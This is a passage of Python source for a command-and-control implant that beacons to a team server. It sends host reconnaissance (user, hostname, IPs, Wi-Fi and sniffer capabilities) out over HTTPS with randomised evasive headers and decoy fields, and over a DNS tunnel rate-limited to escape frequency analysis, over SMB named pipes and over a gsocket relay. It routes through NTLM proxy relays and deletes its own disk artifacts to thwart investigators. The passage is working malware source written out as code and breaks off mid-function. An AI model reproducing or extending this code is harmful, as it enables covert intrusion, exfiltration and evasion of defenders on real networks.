        because the id is not strictly private: it rides inside the
        envelope on HTTPS, and `_rescue_fingerprint`'s neighbour comment
        records that the DNS leg puts the *agent* id on the wire in the
        clear every cycle.

        Two consequences worth stating because they look like costs and
        are not. Rotating the key renames the implant -- but the key is
        baked into a build, so a new key is already a new deployment.
        And two builds on one host now differ, which is the point; two
        copies of *one* build still do not, and that is the half of the
        entry that stays open, because telling them apart needs a
        persistent per-implant file on a target's disk, which is a
        forensic artifact and therefore the operator's call rather than
        this function's.
        """
        if self._identity_path:
            kept = self._persisted_identity(self._identity_path)
            if kept:
                return kept
        raw = f"{platform.node()}:{platform.machine()}"
        try:
            raw += f":{open('/sys/class/net/eth0/address').read().strip()}"
        except (FileNotFoundError, PermissionError):
            pass
        return hmac.new(self._key, raw.encode(),
                        hashlib.sha256).hexdigest()[:16]

    # ── Crypto ──

    def _sequence_path(self) -> str:
        """The counter's file, beside the identity it belongs to."""
        return self._identity_path + ".seq" if self._identity_path else ""

    def _next_sequence(self) -> Optional[int]:
        """The next counter value, persisted before it is returned.

        The *payload* half of replay protection, where the nonce cache is
        the *bytes* half: a key holder can re-encrypt the same payload and
        the cache cannot see it, while a number that only goes up refuses
        it with nothing remembered per message.

        **Written before it is handed out**, with `os.replace` onto the
        file so a crash leaves either the old number or the new one and
        never a torn file. A counter sent before it is persisted is a
        number a crash would let this hand out twice, which is exactly
        the thing it exists to prevent.

        Returns None rather than guessing, in both failure cases, and
        says so:

        * **the file cannot be written** -- the implant must still check
          in, and a number it cannot promise to increase is worse than
          none, because the server would refuse everything after a
          restart;
        * **the file holds something that is not a counter** -- starting
          again at 1 would be the worst answer available, since the
          server has already seen higher numbers for this agent and would
          refuse every check-in from here. No number leaves the nonce
          cache standing underneath.
        """
        path = self._sequence_path()
        if not path:
            return None
        current = 0
        try:
            with open(path) as handle:
                text = handle.read().strip()
            if text:
                current = int(text)
                if current < 0:
                    raise ValueError("negative")
        except FileNotFoundError:
            current = 0
        except (OSError, ValueError) as exc:
            logger.warning(
                "replay sequence at %s is unusable (%s); this envelope "
                "carries no sequence. Starting again at 1 would be refused "
                "by a server that has seen higher, so the nonce cache is "
                "what stands here until the file is repaired or removed",
                path, exc)
            return None
        nxt = current + 1
        try:
            tmp = path + ".new"
            handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC,
                             0o600)
            try:
                os.write(handle, ("%d\n" % nxt).encode())
            finally:
                os.close(handle)
            os.replace(tmp, path)
        except OSError as exc:
            logger.warning(
                "replay sequence could not be written to %s (%s); this "
                "envelope carries no sequence rather than one this implant "
                "cannot promise to increase", path, exc)
            try:
                os.unlink(path + ".new")
            except OSError:
                pass
            return None
        return nxt

    def _encrypt(self, data: dict) -> str:
        # The parameter is a dict and nothing else. Three callers used to
        # hand this an already-serialised value, and both ways of being
        # wrong were invisible: bytes raised TypeError from inside
        # json.dumps and the caller's `except` discarded it, so the SMB and
        # QUIC transports never put a byte on the wire; a str would have
        # been serialised a second time, and the far side would have
        # decrypted a string where it expected a dict, with no error
        # anywhere. The type hint said dict all along -- this makes it true
        # at the boundary, so a future caller finds out immediately.
        # The message names the type and never the value: the argument is
        # plaintext about to be encrypted.
        if not isinstance(data, dict):
            raise TypeError(
                "_encrypt(data) takes a dict, not %s -- pass the mapping, "
                "not a serialised form of it" % type(data).__name__)
        # The counter rides here rather than at the five call sites: one
        # choke point, so no transport can forget it. Only when an
        # identity file is configured, which is what keeps every payload
        # this suite already asserts about unchanged.
        if self._identity_path:
            nxt = self._next_sequence()
            if nxt is not None:
                data = dict(data, seq=nxt)
        plaintext = json.dumps(data, separators=(",", ":")).encode()
        nonce = os.urandom(12)
        ct = _aes_gcm_encrypt(self._key, nonce, plaintext)
        return base64.b64encode(nonce + ct).decode()

    def _decrypt(self, b64: str) -> dict:
        raw = base64.b64decode(b64)
        nonce, ct = raw[:12], raw[12:]
        plaintext = _aes_gcm_decrypt(self._key, nonce, ct)
        return json.loads(plaintext)

    # ── Evasion helpers ──

    def _evasive_url(self, endpoint: str, base: Optional[str] = None) -> str:
        """One request's URL, under the active C2 profile.

        `base` lets a caller aim the same profile at a different socket.
        The default is the parent of the callback URL, which is what this
        did unconditionally before the gsocket leg existed, so every
        existing caller is unchanged. That leg passes the near end of its
        own forward -- and the profile applying inside the pipe too is
        correct, because the far end of it is the same beacon socket.
        """
        if base is None:
            base = self.callback_url.rsplit("/", 1)[0]
        profile_block = self._c2_profile.get(
            "http_post" if endpoint == "result" else "http_get", {})
        uris = profile_block.get("uris", [])
        if uris:
            uri = random.choice(uris).lstrip("/")
            return f"{base}/{uri}"
        suffix = random.choice(_URL_SUFFIXES)
        ts = int(time.time() * 1000)
        qp = f"?_t={ts}&sid={random.randint(10000, 99999)}"
        return f"{base}/{endpoint}{suffix}{qp}"

    def _evasive_headers(self) -> dict:
        profile_block = self._c2_profile.get("http_get", {})
        if profile_block.get("headers") or self._c2_profile.get("useragent"):
            headers = {}
            ua = self._c2_profile.get("useragent", "")
            headers["User-Agent"] = ua if ua else random.choice(_USER_AGENTS)
            headers["Content-Type"] = "application/json"
            for name, value in profile_block.get("headers", {}).items():
                headers[name] = value
            for name, value in profile_block.get("params", {}).items():
                pass
            return headers
        headers = {
            "User-Agent": random.choice(_USER_AGENTS),
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": random.choice(_ACCEPT_LANGUAGES),
            "Content-Type": "application/json",
        }
        extra_keys = random.sample(
            list(_EXTRA_HEADERS.keys()),
            random.randint(2, min(4, len(_EXTRA_HEADERS))),
        )
        for k in extra_keys:
            headers[k] = random.choice(_EXTRA_HEADERS[k])
        return headers

    def _post_headers(self) -> dict:
        profile_block = self._c2_profile.get("http_post", {})
        if profile_block.get("headers") or self._c2_profile.get("useragent"):
            headers = {}
            ua = self._c2_profile.get("useragent", "")
            headers["User-Agent"] = ua if ua else random.choice(_USER_AGENTS)
            headers["Content-Type"] = "application/json"
            for name, value in profile_block.get("headers", {}).items():
                headers[name] = value
            return headers
        return self._evasive_headers()

    def _wrap_payload(self, data: dict) -> dict:
        encrypted = self._encrypt(data)
        field = random.choice(_PAYLOAD_FIELDS)
        payload = {field: encrypted}
        payload.update(_decoy_fields(random.randint(4, 10)))
        return dict(sorted(payload.items()))

    def _unwrap_response(self, body: dict) -> Optional[dict]:
        for field in _PAYLOAD_FIELDS:
            if field in body:
                try:
                    return self._decrypt(body[field])
                except Exception:
                    continue
        for v in body.values():
            if isinstance(v, str) and len(v) > 32:
                try:
                    return self._decrypt(v)
                except Exception:
                    continue
        return None

    # ── Capabilities ──

    def _detect_caps(self) -> list:
        """Capabilities advertised to the C2. Never raises: a beacon with an
        incomplete list is better than one that cannot start."""
        caps = ["batch", "smbloot",
                "windows" if platform.system() == "Windows" else "posix"]
        for probe in (self._probe_dropbox, self._probe_sniffer,
                      self._probe_wifi):
            try:
                caps.extend(probe())
            except Exception as e:
                logger.debug("Capability probe %s failed: %s", probe.__name__, e)
        return caps

    @staticmethod
    def _raccoon_config_paths() -> list:
        from software.c2.beacon_standalone import CONFIG_PATHS
        return list(CONFIG_PATHS)

    def _probe_dropbox(self) -> list:
        # The launcher's word counts even if the config lookup below fails.
        if self._dropbox_hint:
            return ["dropbox"]
        # A Raccoon config on disk is what makes a host a drop-box.
        if any(Path(p).exists() for p in self._raccoon_config_paths()):
            return ["dropbox"]
        return []

    def _configured_capture_dir(self) -> Optional[str]:
        import yaml
        for p in self._raccoon_config_paths():
            if Path(p).exists():
                with open(p) as f:
                    cfg = yaml.safe_load(f) or {}
                return (cfg.get("sniffer") or {}).get("capture_dir") or None
        return None

    def _probe_sniffer(self) -> list:
        capture_dir = getattr(self, "capture_dir", None)
        if not capture_dir:
            capture_dir = self._configured_capture_dir()
        if not capture_dir or not Path(capture_dir).is_dir():
            return []
        # The sniffer writes into one subdirectory per capture profile, and
        # may leave only encrypted (.pcap.gpg) files behind.
        if next(Path(capture_dir).rglob("*.pcap*"), None) is not None:
            return ["sniffer"]
        return []

    def _probe_wifi(self) -> list:
        caps = []
        for name in sorted(os.listdir(_SYSFS_NET)):
            iface = os.path.join(_SYSFS_NET, name)
            if not os.path.exists(os.path.join(iface, "wireless")):
                continue
            if "wifi:scan" not in caps:
                caps.append("wifi:scan")
            driver = os.path.join(iface, "device", "driver")
            if (os.path.exists(driver)
                    and os.path.basename(os.path.realpath(driver))
                    in _MONITOR_DRIVERS):
                caps.append("wifi:monitor")
                break
        return caps

    def _detect_uplink_iface(self) -> Optional[str]:
        """Interface carrying the default route, or None when unsure.

        None makes the safety layer refuse every monitor-mode switch, which
        is safe; a wrong answer could let it cut its own channel. So an
        ambiguous table is reported as None rather than guessed at.
        """
        try:
            if platform.system() == "Windows":
                return self._uplink_from_route_print()
            return self._uplink_from_proc_route()
        except Exception as e:
            logger.debug("Uplink detection failed: %s", e)
            return None

    @staticmethod
    def _lowest_metric_iface(candidates: list) -> Optional[str]:
        if not candidates:
            return None
        best = min(m for m, _ in candidates)
        ifaces = {i for m, i in candidates if m == best}
        return ifaces.pop() if len(ifaces) == 1 else None

    def _uplink_from_proc_route(self) -> Optional[str]:
        candidates = []
        with open(_PROC_NET_ROUTE) as f:
            next(f, None)
            for line in f:
                cols = line.split()
                if len(cols) < 8:
                    continue
                iface, dest, flags, metric, mask = (
                    cols[0], cols[1], cols[3], cols[6], cols[7])
                if dest != "00000000" or mask != "00000000":
                    continue
                try:
                    flags_v, metric_v = int(flags, 16), int(metric)
                except ValueError:
                    continue
                # RTF_UP set, RTF_REJECT clear
                if not flags_v & 0x1 or flags_v & 0x200:
                    continue
                candidates.append((metric_v, iface))
        return self._lowest_metric_iface(candidates)

    def _uplink_from_route_print(self) -> Optional[str]:
        # Windows reports the interface by address, not by name, and the
        # router compares this value against interface *names*. An address
        # would therefore never match, so the safety layer would believe the
        # uplink is known and allow a monitor-mode switch on it — the exact
        # failure "no uplink known" exists to prevent, since that case
        # refuses every switch instead.
        #
        # So: nothing is reported here. Correlating the address back to a
        # name needs a second command, on a platform where the monitor-mode
        # path does not exist at all, so the conservative answer costs
        # nothing and the permissive one costs the channel.
        return None

    # ── System info ──

    def _system_info(self) -> dict:
        info = {
            "id": self._implant_id,
            "agent_id": self._agent_id,
            "hostname": platform.node(),
            "os": f"{platform.system()} {platform.release()}",
            "arch": platform.machine(),
            "pid": os.getpid(),
            "user": os.getenv("USER", os.getenv("USERNAME", "unknown")),
            "uptime": self._get_uptime(),
            "interval": self.interval,
            "local_ips": self._get_local_ips(),
            "proxy_mode": self.proxy_mode,
            "caps": list(self._caps),
            "uplink_iface": self._uplink_iface,
        }
        if self._ntlm_relay:
            # Report the real upstream, not the local relay port — the operator
            # cares about which corporate proxy the traffic exits through.
            info["proxy_active"] = f"{self._ntlm_relay.upstream_url} (NTLM: {self._ntlm_relay.identity})"
        elif self._proxy._active_proxy:
            info["proxy_active"] = self._proxy._active_proxy["url"]
        elif self._proxy_session and self._proxy_session.proxies:
            info["proxy_active"] = next(iter(self._proxy_session.proxies.values()), "none")

        # Only when this beacon has started a tunnel child, so the check-in
        # payload of every build that has no tunnel is byte for byte what
        # it was. A child that has died is reported rather than forgotten:
        # that is the only signal an operator gets for a tunnel that
        # crashed, and it is what confirms a stop they asked for.
        tunnel = self._tunnel_status()
        if tunnel is not None:
            info["tunnel"] = tunnel

        if self._c2_profile:
            p = self._c2_profile
            prof: dict = {"active": True}
            if p.get("useragent"):
                prof["useragent"] = p["useragent"]
            get_b = p.get("http_get", {})
            post_b = p.get("http_post", {})
            if get_b.get("uris"):
                prof["get_uris"] = get_b["uris"]
            if post_b.get("uris"):
                prof["post_uris"] = post_b["uris"]
            if get_b.get("headers"):
                prof["get_headers"] = list(get_b["headers"].keys())
            if post_b.get("headers"):
                prof["post_headers"] = list(post_b["headers"].keys())
            if get_b.get("metadata"):
                prof["metadata_config"] = get_b["metadata"]
            if post_b.get("id"):
                prof["id_config"] = post_b["id"]
            prof["jitter"] = int(self.jitter * 100)
            prof["interval"] = self.interval
            info["c2_profile"] = prof
        else:
            info["c2_profile"] = {"active": False}
        return info

    @staticmethod
    def _get_local_ips() -> list:
        ips = []
        try:
            for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
                addr = info[4][0]
                if addr not in ips and addr != "127.0.0.1":
                    ips.append(addr)
        except Exception:
            pass
        if not ips:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.connect(("8.8.8.8", 80))
                ips.append(s.getsockname()[0])
                s.close()
            except Exception:
                pass
        return ips

    def _get_uptime(self) -> int:
        """How long THIS beacon has been running, in whole seconds.

        It read `/proc/uptime` until 2026-12-04, and the operator
        interface showed both things that were wrong with that. On a host
        without procfs -- macOS, the BSDs -- the file is absent and the
        answer was 0 for ever, so the agent header read `up 0s` from the
        first check-in until the beacon died. And where procfs does exist
        the number is the *host's* uptime, printed by the panel beside
        this process's PID, where `up 3d 4h` reads as "this beacon has
        run three days" and meant "this machine was booted three days
        ago" -- a beacon a minute old on a long-lived server claimed the
        server's age as its own.

        `time.monotonic` and not the wall clock: a beacon outlives an NTP
        step and a hand-set clock, and an uptime that jumps backwards is
        worse than one that is merely wrong.
        """
        return int(max(0.0, time.monotonic() - self._started))

    # ── Timing ──

    def _jittered_sleep(self):
        offset = self.interval * self.jitter
        delay = self.interval + random.uniform(-offset, offset)
        # Still a floor, because jitter can push a delay below it: at 100%
        # jitter the draw reaches zero. The difference from before is that
        # `self.interval` can no longer be smaller than the floor, so this
        # clamps the jitter and not the operator's setting.
        time.sleep(max(_MIN_INTERVAL, delay))

    def _backoff_sleep(self):
        delay = min(5 * (1.5 ** self._consecutive_failures), 300)
        delay += random.uniform(0, delay * 0.2)
        logger.debug("Backoff %.1fs (failures=%d)", delay, self._consecutive_failures)
        time.sleep(delay)

    # ── HTTPS transport ──

    def _https_post(self, endpoint: str, data: dict,
                    base: Optional[str] = None,
                    transport: str = "https") -> Optional[dict]:
        """POST encrypted payload via proxy-aware session; returns decrypted response or None.

        `base` aims the request somewhere other than the callback URL, and
        `transport` says which leg a failure belongs to. Both exist for
        the gsocket leg, which posts these same payloads through a local
        forward: one HTTP client, and one place where the C2 profile, the
        envelope and the decoy fields are applied, rather than a second
        client that would drift from this one. Without `transport` the
        `_record_leg` calls below would file a carrier's failure against
        HTTPS, and an operator would chase a callback URL that is working
        perfectly.
        """
        session = self._proxy_session or self._bound_session()
        if self._is_loopback_base(base):
            # A forward on this host is never reached through a proxy. The
            # leg that passes a loopback base exists for the network where
            # every other leg failed, and a corporate proxy is the
            # commonest reason for that -- so the one deployment it is for
            # is also the one where a proxied session would hand this
            # request to a proxy that cannot reach `127.0.0.1`, and the
            # leg would never work. `trust_env` off for the same reason:
            # `http_proxy` in the implant's environment would do it too.
            #
            # And bare rather than `_bound_session`, which is the one place
            # that is deliberate: the peer is on this host, so the radio
            # rung's route has nothing to do with this connection and its
            # source rule can never match it. Not because the bind would
            # fail -- measured on Linux and on macOS, a socket bound to a
            # non-loopback local address connects to `127.0.0.1` perfectly
            # well, and an earlier comment here claimed otherwise. It is
            # skipped because binding a local forward to an address a
            # radio lease may drop at any moment buys nothing.
            session = _HttpSession()
            session.trust_env = False
            # `verify` is left off here whatever `c2.fallback.https.verify_ssl`
            # says, and that is the one deliberate exception. The peer is
            # `127.0.0.1` on this host, reached through the gsocket leg's
            # own child: no certificate names a loopback forward, so
            # verification could only refuse the leg that exists for the
            # network where every other one failed. The GSRN section of
            # docs/LISTENERS.md states the same thing about that block's
            # `https` scheme.
        hdrs = self._post_headers() if endpoint == "result" else self._evasive_headers()
        try:
            resp = session.post(
                self._evasive_url(endpoint, base),
                json_data=self._wrap_payload(data),
                headers=hdrs,
                timeout=30,
            )
            if resp.status_code == 200:
                body = resp.json()
                result = self._unwrap_response(body)
                return result if result else {}
            if resp.status_code == 407:
                logger.warning("Proxy auth required (407) — set proxy credentials in URL")
                self._record_leg(transport, _RESCUE_CLASSES["auth_required"],
                                 407)
            elif resp.status_code != 200:
                self._record_leg(transport, _RESCUE_CLASSES["http_status"],
                                 resp.status_code)
        except _ProxyError as e:
            logger.debug("Proxy error on %s: %s — retrying direct", endpoint, e)
            # A proxy that exists and refused us is a different situation
            # from no proxy at all, and the operator needs to know which.
            self._rescue_flags |= _RESCUE_FLAG_PROXY_FOUND
            # _ProxyError covers every proxy problem, including one that
            # refused the connection or timed out. Only a 407 means it
            # wants credentials, and that is recorded above where the
            # status code is actually known.
            self._record_leg(transport, _rescue_class_of(e))
            direct = self._post_direct(endpoint, base, data, hdrs)
            if direct is not None:
                return direct
        except Exception as e:
            logger.debug("HTTPS %s failed: %s", endpoint, e)
            self._record_leg(transport, _rescue_class_of(e))
            # **And the same retry here, but only while the radio rung
            # holds a lease.** `_ProxyError` above is raised only when
            # urllib's reason string happens to contain "proxy" or
            # "tunnel", so a proxy that simply refused the connection --
            # `[Errno 111] Connection refused` -- arrives in this arm
            # instead, and the one fallback written for exactly that case
            # never ran. That matters on the ladder's ordinary climb:
            # rung 2 borrows the host's proxy at hour 1 and rung 3 moves
            # this implant onto its own radio at hour 5, where an RFC1918
            # proxy on the tapped network does not exist.
            #
            # Gated on the lease and not on `session.proxies` alone,
            # because ungated it was a behaviour change for every
            # proxied build that never enabled this feature: a proxy
            # timeout on an ordinary cycle would have produced a direct
            # 443 to the team server on a proxy-only network -- a
            # blocked-egress log line to a known destination, once per
            # beacon interval, for ever. No `proxy_found` flag either: a
            # proxy that cannot be reached at all is not a proxy this
            # network *has*, and that bit goes to the operator's panel.
            if session.proxies and self._way_out_source:
                direct = self._post_direct(endpoint, base, data, hdrs)
                if direct is not None:
                    return direct
        return None

    def _post_direct(self, endpoint, base, data, hdrs) -> Optional[dict]:
        """The same POST with no proxy at all, or None. Raises nothing.

        Through `_bound_session`, so a retry that bypasses the proxy does
        not also bypass the radio rung's source bind and leave by the
        dead tapped port. `trust_env` off, so the environment's proxies
        do not put back what this is getting out of the way.
        """
        try:
            direct = self._bound_session()
            direct.trust_env = False
            resp = direct.post(
                self._evasive_url(endpoint, base),
                json_data=self._wrap_payload(data),
                headers=hdrs,
                timeout=30,
            )
            if resp.status_code == 200:
                body = resp.json()
                result = self._unwrap_response(body)
                return result if result else {}
        except Exception:
            pass
        return None

    @staticmethod
    def _is_loopback_base(base: Optional[str]) -> bool:
        """Whether `base` names a socket on this host.

        Read off the URL rather than resolved: this is on the request path
        of a leg that exists for hostile networks, and a DNS lookup to
        decide whether to use a proxy is a lookup answered by whoever
        controls the resolver.
        """
        if not base:
            return False
        netloc = base.split("://", 1)[-1].split("/", 1)[0]
        if "@" in netloc:
            netloc = netloc.rsplit("@", 1)[1]
        host = netloc.rsplit(":", 1)[0] if ":" in netloc else netloc
        host = host.strip("[]").lower()
        return host.startswith("127.") or host in ("localhost", "::1")

    def _register_https(self) -> bool:
        info = self._system_info()
        info["action"] = "register"
        return self._adopt_registration(self._https_post("register", info))

    def _adopt_registration(self, answer: Optional[dict]) -> bool:
        """Take the identity the server assigned, and say whether we did.

        An answer counts as a registration only when it carries
        `success`, which is what `_handle_register` replies and what no
        other action replies: a check-in answer is tasking or `{}`, so
        this cannot read an empty queue as an identity.

        It exists because `_agent_id` used to be adopted in
        `_register_https` and nowhere else, while the SMB, QUIC and
        gsocket rungs of `_beacon_loop` promoted `_registered` on their
        own. An implant that registered over any leg but HTTPS therefore
        filed every result afterwards under its *implant* id -- and
        `_handle_result` keys the agent's `history` by the name the
        server assigned, so that work never appeared against the agent at
        all. Registering without adopting the id is half a registration,
        and the fix belongs in one place rather than in four rungs that
        would drift.
        """
        if not (answer and answer.get("success")):
            return False
        self._agent_id = answer.get("agent_id", self._implant_id)
        self._registered = True
        logger.info("Registered as %s", self._agent_id)
        return True

    def _registration_legs(self) -> List[str]:
        """The upstream legs a registration can be attempted over now.

        Walked in `_RESCUE_UPSTREAM`'s order, which is the chain's order
        with `dns` removed -- and removed for the reason that constant
        gives: DNS carries nothing *out*, so a registration sent over it
        could never be followed by a result. Taking the order from there
        rather than restating it is what keeps the two from drifting when
        a sixth leg arrives.

        The gsocket leg is a candidate only when its carrier is already
        up. That is not an optimisation: the latch is the operator's
        decision, and a registration that started `gs-netcat` would make
        every healthy implant hold a connection to the Global Socket
        Relay Network for the life of the process. `_gsocket_ready`
        starts nothing -- with no child it answers False at once -- so a
        gsocket-only implant finds nothing to register over at beacon
        start, the preamble skips, and the leg registers from inside the
        loop on the cycle after the latch brought the carrier up, through
        the `action=register` arm `_beacon_gsocket` already carries.
        """
        enabled = {
            "https": self.https_enabled,
            "smb": self.smb_enabled,
            "quic": self.quic_enabled,
            "gsocket": self.gsocket_enabled and self._gsocket_ready(),
        }
        # `.get` and not `[]`: this runs in the beacon's main loop, and a
        # sixth name in `_RESCUE_UPSTREAM` that nobody added here would
        # otherwise raise a KeyError on an implant rather than cost that
        # one leg a registration.
        return [leg for leg in _RESCUE_UPSTREAM if enabled.get(leg)]

    def _register_upstream(self) -> bool:
        """Register over the first enabled upstream leg that answers.

        The preamble was gated on `https_enabled`, which was true enough
        while HTTPS was the only leg carrying an `action=register` of its
        own. The configuration this exists for is the one where it is
        off: an implant whose four original legs are all blocked reaches
        the team server over gsocket alone, and gated on HTTPS it would
        never register, never appear in the fleet, and look healthy from
        every other angle.

        Nothing is dropped by trying a check-in method here. Each of the
        other three sends `action=register` while `_registered` is False,
        which it is at both call sites -- the preamble has never
        registered, and the re-registration arm clears it first -- and
        the reply to a registration is an identity and never tasking.

        The four names below are the only ones `_registration_legs` can
        return, which is why the last arm is an `else`: a name it did not
        recognise would otherwise leave `delivered` unbound and raise in
        the beacon's main loop.
        """
        for leg in self._registration_legs():
            if leg == "https":
                # The one leg with a registration call of its own: its
                # check-in does not carry the register action itself.
                delivered = self._register_https()
            elif leg == "smb":
                delivered = self._adopt_registration(self._beacon_smb())
            elif leg == "quic":
                delivered = self._adopt_registration(self._beacon_quic())
            else:
                delivered = self._adopt_registration(self._beacon_gsocket())
            if delivered:
                return True
        return False

    def _start_cycle(self):
        """Clear what the last cycle learned.

        A failure from three cycles ago riding along in a rescue would make
        an operator read a stale reason as a current one, which is worse
        than no reason at all.
        """
        self._leg_status = {}
        self._rescue_flags = 0

    def _record_leg(self, transport: str, klass: int, code: int = 0):
        """Keep why one leg produced nothing. Never raises.

        Called from the four transport methods beside the debug log they
        already write. It clamps rather than validates: this sits on the
        failure path of every check-in, and a beacon that crashed while
        recording why it could not reach anywhere would be the worst
        possible trade.
        """
        try:
            self._leg_status[transport] = (int(klass), max(0, min(int(code),
                                                                  0xFFFF)))
        except Exception:
            pass

    # ── The rescue ──
    #
    # One query per exhaustion, and only when the resolver has shown it
    # answers. The detectable property of a DNS tunnel is rate and volume,
    # so the trigger is a latch and not an interval: one exhaustion, one
    # query, and nothing for a frequency analysis to find.

    _RESCUE_MAX_NAME = 253

    def _leg_recovered(self):
        """A leg delivered something: arm the latch for the next failure.

        And close the stuck window with it, which is the same event seen
        from the decider's side: the window closes when any upstream leg
        delivers, so the counter that says how long this outage has lasted
        and the budget it has spent both go back to where a fresh beacon
        starts. All four together and in one place, because a window that
        reopened already spent would be an implant that had quietly
        stopped deciding -- and the one caller of this is the one arm of
        `_beacon_loop` where an upstream leg delivered.

        **The radio rung's source binding is not among them**, and that is
        a correction rather than an omission. A leg delivering while the
        bind holds is the moment that rung is *working*: the traffic left
        by the leased address and took table 100. Dropping it here put the
        next cycle back out of the dead tapped port with `_stuck_cycles`
        reset to zero -- so the implant had to climb five hours again to
        re-run the rung, for ever, one delivering cycle per climb. A bind
        that has gone wrong is still re-decided: the implant goes dark,
        climbs to rung 3 again, and `_egress_radio` either re-associates
        or rolls back, and the rollback is where the unbind belongs.
        """
        self._rescue_sent = False
        self._rescue_answered = False
        self._stuck_cycles = 0
        self._egress_spent = 0
        # **The stashed credential goes, and only the credential.** The
        # stash holds the proxy, the headers and `trust_env` the implant
        # was using on the tapped port before the radio took over, and
        # the headers are where the borrow rung puts a third party's
        # `Proxy-Authorization`: the bind deliberately survives this
        # call, so the stash survived with it, and a rollback in a
        # *later* outage put a weeks-old Basic token back on the session
        # and replayed it against the host's proxy -- which is how "an
        # account that locks out" happens. Two guards exist against a
        # capture crossing outages and both are about the borrow *file*,
        # not about this copy in memory.
        #
        # Dropping the whole stash was worse, and a review measured it:
        # the rollback is the only way back to the tapped port, and with
        # no stash it takes the radio session's own emptiness -- so the
        # implant came back with no proxy at all and `trust_env` off,
        # which is `c2.proxy.mode: none` applied with nobody asking. On a
        # `proxy.ntlm.enabled` build that is the relay's loopback URL
        # gone, and the relay is the reason a direct POST does not work.
        if self._way_out_tapped_path is not None:
            proxies, _headers, trust_env = self._way_out_tapped_path
            self._way_out_tapped_path = (proxies, {}, trust_env)
        # The one file this project puts on the disk goes with them: the
        # window is over, so the artefact that described it is removed
        # rather than left for the next reader -- or the next investigator
        # -- to find. Raises nothing.
        self._way_out_clear_state()

    def _rescue_name(self) -> Optional[str]:
        """The query name, or None when it will not fit.

        Not truncated when it is too long. A truncated record decrypts to
        nothing, and at the server that is indistinguishable from an
        attacker's noise -- so a zone with no room is a configuration fact
        to report, not a payload to mangle.
        """
        agent = self._agent_id or self._implant_id
        raw = _rescue_pack(self._leg_status, self._rescue_flags,
                           _rescue_fingerprint(agent))
        wrapped = self._encrypt(
            {_RESCUE_WRAPPER_KEY: base64.b64encode(raw).decode()})
        try:
            one, two = _rescue_to_labels(wrapped)
        except ValueError as exc:
            logger.debug("rescue: %s", exc)
            return None
        encoded_id = base64.b32encode(
            agent.encode()).decode().rstrip("=").lower()
        name = "%s.%s.%s.%s.%s" % (one, two, encoded_id, _RESCUE_MARKER,
                                   self.dns_domain)
        if len(name) > self._RESCUE_MAX_NAME:
            logger.debug(
                "rescue: the name would be %d characters, over the %d DNS "
                "allows; the zone leaves no room and nothing was sent",
                len(name), self._RESCUE_MAX_NAME)
            return None
        return name

    def _maybe_rescue(self) -> Optional[dict]:
        """Say why we are stuck, once, if anything can carry it.

        Returns whatever tasking came back, so the rescue reports and
        collects the next instruction in one exchange rather than two.
        """
        if not self.dns_enabled or self._rescue_sent:
            return None
        # The resolver must have shown that it answers. Without that the
        # query is noise with no recipient -- and that case is exactly the
        # one a model on the drop-box would be for.
        if not self._rescue_flags & _RESCUE_FLAG_DNS_ANSWERED:
            return None
        name = self._rescue_name()
        if name is None:
            return None
        # Set **before** the query, not after it, so a lost UDP packet
        # costs this episode's rescue rather than producing a retry. That
        # is the point: a retry is a rate, and a rate is what a resolver's
        # logs notice. The cost is real and bounded -- one dropped packet
        # means no rescue until an upstream leg recovers and clears the
        # latch -- and it is the trade this channel is built on. The
        # review that found this asked for the reason to sit here rather
        # than only in a ledger, which is why it does.
        self._rescue_sent = True
        try:
            results = _dns_query(name, "TXT", self.dns_resolver, timeout=10,
                                 source=self._way_out_source)
        except Exception as e:
            logger.debug("rescue: query failed: %s", e)
            return None
        for txt in results or ():
            try:
                return self._decrypt(txt)
            except Exception:
                # Same rule as _beacon_dns: a record that does not decrypt
                # is not tasking, whoever answered the query.
                continue
        return None

    def _beacon_https(self) -> Optional[dict]:
        info = self._system_info()
        info["action"] = "beacon"
        return self._https_post("beacon", info)

    def _send_result_https(self, task_id: str, status: str, output: str,
                           data: Optional[dict] = None):
        result = {
            "action": "result",
            "agent_id": self._agent_id or self._implant_id,
            "task_id": task_id,
            "status": status,
            "output": output,
        }
        if data:
            result["data"] = data
        self._https_post("result", result)

    # ── DNS transport ──

    def _beacon_dns(self) -> Optional[dict]:
        try:
            agent = self._agent_id or self._implant_id
            encoded_id = base64.b32encode(agent.encode()).decode().rstrip("=").lower()
            query = f"{encoded_id}.b.{self.dns_domain}"

            status = {}
            results = _dns_query(query, "TXT", self.dns_resolver, timeout=10,
                                 source=self._way_out_source,
                                 status=status)
            rcode = status.get("rcode", 0)
            if rcode:
                # SERVFAIL and NXDOMAIN are not answers. Recording them as
                # one would send a rescue into a resolver that will never
                # carry it -- noise with no recipient, which is the one
                # thing the trigger is meant to prevent.
                self._record_leg("dns", _RESCUE_CLASSES["resolve_failed"],
                                 rcode)
            else:
                # The resolver answered. Whether it carried tasking is a
                # separate question, and conflating the two is what makes a
                # DNS-only beacon unexplainable: `None` from here would
                # otherwise mean both "no route out" and "nothing queued".
                self._rescue_flags |= _RESCUE_FLAG_DNS_ANSWERED
                self._record_leg("dns", _RESCUE_CLASSES["answered"])
            for txt in results:
                try:
                    return self._decrypt(txt)
                except Exception:
                    # This used to fall back to json.loads(b64decode(txt)),
                    # so anyone able to answer the TXT query could task the
                    # implant without the key. A record that does not decrypt
                    # is not tasking; try the next one.
                    continue
        except Exception as e:
            logger.debug("DNS beacon failed: %s", e)
            self._record_leg("dns", _RESCUE_CLASSES["resolve_failed"])
        return None

    # ── SMB named-pipe transport ──

    def _smb_connect(self) -> Optional[socket.socket]:
        """Connect to SMB server and open a named pipe for C2 comms."""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(15)
            self._way_out_bind_socket(sock)
            host = self.smb_server
            port = 445
            if ":" in host:
                host, port = host.rsplit(":", 1)
                port = int(port)
            sock.connect((host, port))

            # SMB2 Negotiate
            neg = self._smb2_negotiate_request()
            sock.sendall(self._smb_netbios_wrap(neg))
            resp = self._smb_recv(sock)
            if not resp or resp[12:14] != b"\x00\x00":
                sock.close()
                return None

            # SMB2 Session Setup (anonymous/null)
            sess = self._smb2_session_setup()
            sock.sendall(self._smb_netbios_wrap(sess))
            resp = self._smb_recv(sock)
            if not resp:
                sock.close()
                return None
            self._smb_session_id = resp[44:52]

            # SMB2 Tree Connect to IPC$
            tree = self._smb2_tree_connect_request(host)
